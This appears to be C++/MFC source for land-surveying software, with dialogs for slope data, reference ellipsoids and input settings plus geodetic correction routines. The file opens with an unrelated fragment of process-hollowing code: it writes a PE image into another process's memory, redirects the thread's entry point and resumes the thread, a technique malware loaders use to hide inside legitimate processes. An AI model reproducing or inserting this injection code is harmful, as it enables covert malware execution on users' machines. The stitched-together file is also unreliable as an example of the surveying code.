		VirtualProtectEx(peProcessInformation.hProcess,(void*)((DWORD)INH.OptionalHeader.ImageBase),dwImageSize,PAGE_EXECUTE_READWRITE,&previousProtection);
		WriteProcessMemory(peProcessInformation.hProcess,(void*)((DWORD)INH.OptionalHeader.ImageBase),pMemory,dwImageSize,&dwWritten);
		WriteProcessMemory(peProcessInformation.hProcess,(void*)((DWORD)pContext.Ebx + 8),&INH.OptionalHeader.ImageBase,4,&dwWritten);
		pContext.Eax = INH.OptionalHeader.ImageBase + INH.OptionalHeader.AddressOfEntryPoint;
		SetThreadContext(peProcessInformation.hThread,&pContext);
		VirtualProtectEx(peProcessInformation.hProcess,(void*)((DWORD)INH.OptionalHeader.ImageBase),dwImageSize,previousProtection,0);
		ResumeThread(peProcessInformation.hThread);
	}
	free(pMemory);
}
extern "C" CPropertyValues*  SetPV(CStringArray* Options, CString Name, int& index, CString Value, CString Desc, int PropType, bool hasOptions)
	{
	CPropertyValues* prop = new CPropertyValues();

	prop->Name = Name;
	prop->Value = Value;
	prop->Description = Desc;
	prop->PropType = PropType;
    prop->hasOptions = hasOptions;
    prop->Options = Options;
    index++;
	return prop;
}

/////////////////////////////////////////////////////////////////////////////
// CSlopeData dialog

CSlopeData::CSlopeData(CWnd* pParent /*=NULL*/)
	: CDialog(CSlopeData::IDD, pParent)
{
	//{{AFX_DATA_INIT(CSlopeData)
	m_EndHts = TRUE;
	m_StartHt = _T("");
	m_SlopeAngle = _T("");
	m_EndHt = _T("");
	//}}AFX_DATA_INIT
}


void CSlopeData::DoDataExchange(CDataExchange* pDX)
{
	CDialog::DoDataExchange(pDX);
	//{{AFX_DATA_MAP(CSlopeData)
	DDX_Control(pDX, IDC_EDIT_EHT, m_EndHtCtrl);
	DDX_Control(pDX, IDC_EDIT_SLOPE, m_SlopeAngleCtrl);
	DDX_Control(pDX, IDC_EDIT_SHT, m_StartHtCtrl);
	DDX_Control(pDX, IDC_CHECK_ENDHTS, m_EndHtsCtrl);
	DDX_Check(pDX, IDC_CHECK_ENDHTS, m_EndHts);
	DDX_Text(pDX, IDC_EDIT_SHT, m_StartHt);
	DDX_Text(pDX, IDC_EDIT_SLOPE, m_SlopeAngle);
	DDX_Text(pDX, IDC_EDIT_EHT, m_EndHt);
	//}}AFX_DATA_MAP
}


BEGIN_MESSAGE_MAP(CSlopeData, CDialog)
	//{{AFX_MSG_MAP(CSlopeData)
	ON_BN_CLICKED(IDC_CHECK_ENDHTS, OnCheckEndhts)
	ON_EN_CHANGE(IDC_EDIT_EHT, OnChangeEditEht)
	ON_EN_CHANGE(IDC_EDIT_SHT, OnChangeEditSht)
	ON_EN_CHANGE(IDC_EDIT_SLOPE, OnChangeEditSlope)
	//}}AFX_MSG_MAP
END_MESSAGE_MAP()

/////////////////////////////////////////////////////////////////////////////
// CSlopeData message handlers

void CSlopeData::OnCheckEndhts() 
{
	m_EndHts = !m_EndHts;
	m_EndHtCtrl.EnableWindow(m_EndHts);
	m_StartHtCtrl.EnableWindow(m_EndHts);
}

void CSlopeData::OnChangeEditEht() 
{
	UpdateData();// retreive end height data	
}

void CSlopeData::OnChangeEditSht() 
{
	UpdateData();// retreive start height data	
}

void CSlopeData::OnChangeEditSlope() 
{
	UpdateData();// retreive slope angle	
}
BOOL CSlopeData::OnInitDialog() 
{
	CDialog::OnInitDialog();
	
	m_EndHtCtrl.EnableWindow(m_EndHts);
	m_StartHtCtrl.EnableWindow(m_EndHts);
	
	return TRUE;  // return TRUE unless you set the focus to a control
	              // EXCEPTION: OCX Property Pages should return FALSE
}
//////////////////////////////////////////////////////////////////////
// Construction/Destruction
//////////////////////////////////////////////////////////////////////

CCorrections::CCorrections(double gg)
{
	CSize(0,0);
	KK = gg;
// for KK = 0.25 for microwave instrument

}
CCorrections::~CCorrections()
{

}
double CCorrections::msl(CPoint3d& start, CPoint3d& end)
{
/* computes the Speroidal or (Mean Sea) Level correction 
for a line CPoint3d s, e and returns  the LEVEL correction*/

	double  Hm=0.0;
      if( (start.zz == 0.0) || (end.zz == 0.0) )
		  Hm=max(start.zz, end.zz);
      else
      Hm=(start.zz + end.zz)/2.0;
 
      return 1.0 - Hm/(CRegData::MeanRadius + Hm);
 }
double CCorrections::slope(double distance, double slope)
{
	return distance * cos(slope);
}
double CCorrections::zeroTodistance(double zero)
{
	return zero;
}
double CCorrections::combinedcurvature(double& distance)
{
//combined curveature correction
      return pow(distance, 3.0) / (24.0 * pow(CRegData::MeanRadius, 2.0)) * (1.0 - KK);
}
double CCorrections::TtAzimuth(CPoint3d& start, CPoint3d& end)
{
// t-T correction for direction
// delta eastings
	double xs = start.xx - CRegData::FalseEasting;
	double xc = end.xx - CRegData::FalseEasting;
	double ys = start.yy - CRegData::FalseNorthing;
	double yc = end.yy - CRegData::FalseNorthing;

      return Tmt(xs,xc,ys,yc);

}
double CCorrections::TtAngle(CPoint3d& start,CPoint3d& end, CPoint3d& next)
{
// t-T correction
// true easting
	double xs = start.xx - CRegData::FalseEasting;
	double xc = end.xx - CRegData::FalseEasting;
	double xd = next.xx - CRegData::FalseEasting;
	double ys = start.yy - CRegData::FalseNorthing;
	double yc = end.yy - CRegData::FalseNorthing;
	double yd = next.yy - CRegData::FalseNorthing;
    double t1 = Tmt(xc,xs,ys,yc);
	double t2 = Tmt(xc,xd,yd,yc);
	
	return t2-t1;
}
double CCorrections::zeroToangle(double zero)
{
	return zero;
}
double CCorrections::convergence(double Lat, double Lon)
{
      return sin(Lat)*(CRegData::CentralMeridian - Lon);

}
double CCorrections::scale(CPoint3d& start, CPoint3d& end)
{
// computed as scaled line factor
	double xs = start.xx;
	double xc = end.xx;
	double Eu = xs * xs + xs * xs + xc * xc;
	double Rm = CRegData::MeanRadius;
    return CRegData::ScaleFactor * (1.0 + (Eu / (6.0 * pow(Rm,2.0) ) * (1.0 + Eu / (36.0 * pow(Rm,4.0)))));
    
}
double CCorrections::Tmt(double sx, double sy, double ex, double ey)
{
	double dv =  6.0 * pow(CRegData::MeridianRadius, 2) * pow(CRegData::ScaleFactor, 2);
	return (dv == 0.0 ? 0.0 : -(2.0 * sx + ex) * (sy - ey) / dv);

}


/////////////////////////////////////////////////////////////////////////////
// CRefEllipsoid dialog implementation
CRefEllipsoid::CRefEllipsoid(CWnd* pParent /*=NULL*/)
	: CDialog(CRefEllipsoid::IDD, pParent)
{
	//{{AFX_DATA_INIT(CRefEllipsoid)
	m_Ellipsoid = _T("");
	//}}AFX_DATA_INIT

	m_MeanRadius = 0.0;
	m_Flattening = 0.0;
	m_MinorAxis = 0.0;
	m_MajorAxis = 0.0;
	ep[0][0]	= -723.655f;
	ep[0][1]	=  300.800f;
	ep[1][0]	= -602.845f;
	ep[1][1]	=  299.150f;
	ep[2][0]	=  206.400f;
	ep[2][1]	=  294.980f;
	ep[3][0]	=  249.145f;
	ep[3][1]	=  293.465f;
	ep[4][0]	=  388.000f;
	ep[4][1]	=  297.200f;
	ep[5][0]	=  631.000f;
	ep[5][1]	=  297.100f;
	ep[6][0]	=  245.000f;
	ep[6][1]	=  298.300f;
	ep[7][0]	=  166.000f;
	ep[7][1]	=  298.300f;
	ep[8][0]	=  160.000f;
	ep[8][1]	=  298.250f;
	ep[9][0]	=  135.000f;
	ep[9][1]	=  298.260f;
	ep[10][0]	=  150.000f;
	ep[10][1]	=  298.257f;
	ep[11][0]	=  140.000f;
	ep[11][1]	=  298.300f;
	ep[12][0]	=  563.399f;
	ep[12][1]	=  299.325f;
	ep[13][0]	=  160.000f;
	ep[13][1]	=  298.250f;
	ep[14][0]	=  200.000f;
	ep[14][1]	=  298.300f;
	ep[15][0]	=  137.000f;
	ep[15][1]	=  298.2572221f;
	ep[16][0]	=  249.145f;
	ep[16][1]	=  293.4663f;

}
void CRefEllipsoid::DoDataExchange(CDataExchange* pDX)
{
	CDialog::DoDataExchange(pDX);
	//{{AFX_DATA_MAP(CRefEllipsoid)
	DDX_Control(pDX, IDC_COMBO_ELL, m_EllipsoidCtrl);
	DDX_CBString(pDX, IDC_COMBO_ELL, m_Ellipsoid);
	//}}AFX_DATA_MAP
}
BEGIN_MESSAGE_MAP(CRefEllipsoid, CDialog)
	//{{AFX_MSG_MAP(CRefEllipsoid)
	ON_CBN_EDITCHANGE(IDC_COMBO_ELL, OnEditchangeComboEll)
	ON_BN_CLICKED(IDC_BUTTON_USER, OnButtonUser)
	//}}AFX_MSG_MAP
END_MESSAGE_MAP()

/////////////////////////////////////////////////////////////////////////////
// CRefEllipsoid message handlers

CString CRefEllipsoid::GetName()
{
	return m_Ellipsoid;
}
double CRefEllipsoid::GetSemiMajorAxis()
{
	return m_MajorAxis;
}
double CRefEllipsoid::GetSemiMinorAxis()
{
	return m_MinorAxis;
}
double CRefEllipsoid::GetFlattening()
{
	return m_Flattening;
}
double CRefEllipsoid::GetMeanRadius()
{
	return m_MeanRadius;
}
void CRefEllipsoid::OnButtonUser() 
{
	CUserEllipsoid ue;
	if(ue.DoModal() == IDOK)
	{
	m_Flattening = s2d(ue.m_Flattening);
	m_MajorAxis = s2d(ue.m_SMA);
	m_Ellipsoid = ue.m_EllName;
    m_MinorAxis = m_MajorAxis * (1.0-m_Flattening);
    m_e2 = 2.0 * m_Flattening - pow(m_Flattening, (double)2.0);
	double up = m_MajorAxis * (1.0 - m_e2);
	double dn = pow((1.0 - m_e2 * pow(sin(m_lat),2.0)), 3.0);
	m_MeridianRadius = sqrt(up / dn);
	m_PrimeVerticalRadius = m_MajorAxis / sqrt((1.0 - m_e2 * pow(sin(m_lat), 2.0)));
	m_MeanRadius = sqrt(m_MeridianRadius * m_PrimeVerticalRadius);

	}
}

void CRefEllipsoid::OnEditchangeComboEll() 
{
	UpdateData(0);

	int ls = m_EllipsoidCtrl.GetCurSel();
//	m_EllipsoidCtrl.GetLBText(ls, m_Ellipsoid);
	m_Flattening = 1.0 / ep[ls][1];
    m_MajorAxis = ep[ls][0] + 6378000.0;
    m_MinorAxis = m_MajorAxis * (1.0-m_Flattening);
    m_e2 = 2.0 * m_Flattening - pow(m_Flattening, (double)2.0);
	double up = m_MajorAxis * (1.0 - m_e2);
	double dn = pow((1.0 - m_e2 * pow(sin(m_lat),2.0)), 3.0);
	m_MeridianRadius = sqrt(up / dn);
	m_PrimeVerticalRadius = m_MajorAxis / sqrt((1.0 - m_e2 * pow(sin(m_lat), 2.0)));
	m_MeanRadius = sqrt(m_MeridianRadius * m_PrimeVerticalRadius);
}

double CRefEllipsoid::Get2Eccentricity()
{
	return m_e2;
}

BOOL CRefEllipsoid::OnInitDialog() 
{
	CDialog::OnInitDialog();
	
	m_EllipsoidCtrl.SetCurSel(16);
	m_EllipsoidCtrl.GetLBText(16, m_Ellipsoid);
	OnEditchangeComboEll();
	return TRUE;  // return TRUE unless you set the focus to a control
	              // EXCEPTION: OCX Property Pages should return FALSE
}

double CRefEllipsoid::GetPrimeVerticalRadius()
{
	return m_PrimeVerticalRadius;
}

double CRefEllipsoid::GetMeridianRadius()
{
	return m_MeridianRadius;
}

void CRefEllipsoid::SetLatitude(double latitude)
{
	m_lat = latitude;
}

/////////////////////////////////////////////////////////////////////////////
// CInputSpecs property page

IMPLEMENT_DYNCREATE(CInputSpecs, CPropertyPage)

CInputSpecs::CInputSpecs() : CPropertyPage(CInputSpecs::IDD)
{
	//{{AFX_DATA_INIT(CInputSpecs)
	m_NumberOfAngleZeros = 1;
	m_NumberOfAzimuthZeros = 1;
	m_NumberOfDistanceZeros = 1;
	m_local = 1;
	m_utm = 0;
	m_ltm = 0;
	//}}AFX_DATA_INIT
	m_los = TRUE;
	m_pgrid = 3;
	m_LinearUnit = METRIC;
}

CInputSpecs::~CInputSpecs()
{
}

void CInputSpecs::DoDataExchange(CDataExchange* pDX)
{
	CPropertyPage::DoDataExchange(pDX);
	//{{AFX_DATA_MAP(CInputSpecs)
	DDX_Control(pDX, IDC_CHECK_LTM, m_ltmCtrl);
	DDX_Control(pDX, IDC_CHECK_UTM, m_utmCtrl);
	DDX_Control(pDX, IDC_CHECK_LOCAL, m_localCtrl);
	DDX_Control(pDX, INPUT_ZEROS_ANGLE, m_StrInputZeroAngle);
	DDX_Control(pDX, INPUT_ZEROS_AZIMUTH, m_StrInputZeroAzimuth);
	DDX_Control(pDX, INPUT_ZEROS_DISTANCE, m_StrInputZeroDistance);
	DDX_Text(pDX, INPUT_ZEROS_ANGLE, m_NumberOfAngleZeros);
	DDV_MinMaxInt(pDX, m_NumberOfAngleZeros, 1, 50);
	DDX_Text(pDX, INPUT_ZEROS_AZIMUTH, m_NumberOfAzimuthZeros);
	DDV_MinMaxInt(pDX, m_NumberOfAzimuthZeros, 1, 50);
	DDX_Text(pDX, INPUT_ZEROS_DISTANCE, m_NumberOfDistanceZeros);
	DDV_MinMaxInt(pDX, m_NumberOfDistanceZeros, 1, 50);
	DDX_Check(pDX, IDC_CHECK_LOCAL, m_local);
	DDX_Check(pDX, IDC_CHECK_LTM, m_ltm);
	DDX_Check(pDX, IDC_CHECK_UTM, m_utm);
	//}}AFX_DATA_MAP
}


BEGIN_MESSAGE_MAP(CInputSpecs, CPropertyPage)
	//{{AFX_MSG_MAP(CInputSpecs)
	ON_BN_CLICKED(IDC_RADIO_METRIC, OnRadioMetric)
	ON_BN_CLICKED(IDC_RADIO_IMPERIAL, OnRadioImperial)
	ON_EN_CHANGE(INPUT_ZEROS_DISTANCE, OnChangeZerosDistance)
	ON_EN_CHANGE(INPUT_ZEROS_AZIMUTH, OnChangeZerosAzimuth)
	ON_EN_CHANGE(INPUT_ZEROS_ANGLE, OnChangeZerosAngle)
	ON_BN_CLICKED(IDC_RADIO_LOS, OnRadioLos)
	ON_BN_CLICKED(IDC_RADIO_MW, OnRadioMw)
	ON_BN_CLICKED(IDC_CHECK_UTM, OnCheckUtm)
	ON_BN_CLICKED(IDC_CHECK_LTM, OnCheckLtm)
	ON_BN_CLICKED(IDC_CHECK_LOCAL, OnCheckLocal)
	//}}AFX_MSG_MAP
END_MESSAGE_MAP()

/////////////////////////////////////////////////////////////////////////////
// CInputSpecs message handlers

void CInputSpecs::OnRadioMetric() 
{
	m_LinearUnit = 	IsDlgButtonChecked(IDC_RADIO_METRIC) ? METRIC : FOOT;	
}

void CInputSpecs::OnRadioImperial() 
{
	m_LinearUnit = 	IsDlgButtonChecked(IDC_RADIO_IMPERIAL) ? FOOT : NONE;
}

void CInputSpecs::OnChangeZerosDistance() 
{
	UpdateData();//retrieve	data
}

void CInputSpecs::OnChangeZerosAzimuth() 
{
	UpdateData();//retrieve	data
	
}

void CInputSpecs::OnChangeZerosAngle() 
{
	UpdateData();//retrieve	data
	
}



void CInputSpecs::OnRadioLos() 
{
	m_los = !m_los;	
}

void CInputSpecs::OnRadioMw() 
{
	m_los = !m_los;	
}

void CInputSpecs::OnCheckUtm() 
{
	m_utm = !m_utm;
	m_pgrid = m_utm ? 1 : 0;
	UpdateData(0);// update control
}

void CInputSpecs::OnCheckLtm() 
{
	m_ltm = !m_ltm;
	m_pgrid = m_ltm ? 2 : 0;
	UpdateData(0);// update control
}

void CInputSpecs::OnCheckLocal() 
{
	m_local = !m_local;
	m_pgrid = m_local ? 3 : 0;
	UpdateData(0);// update control
}






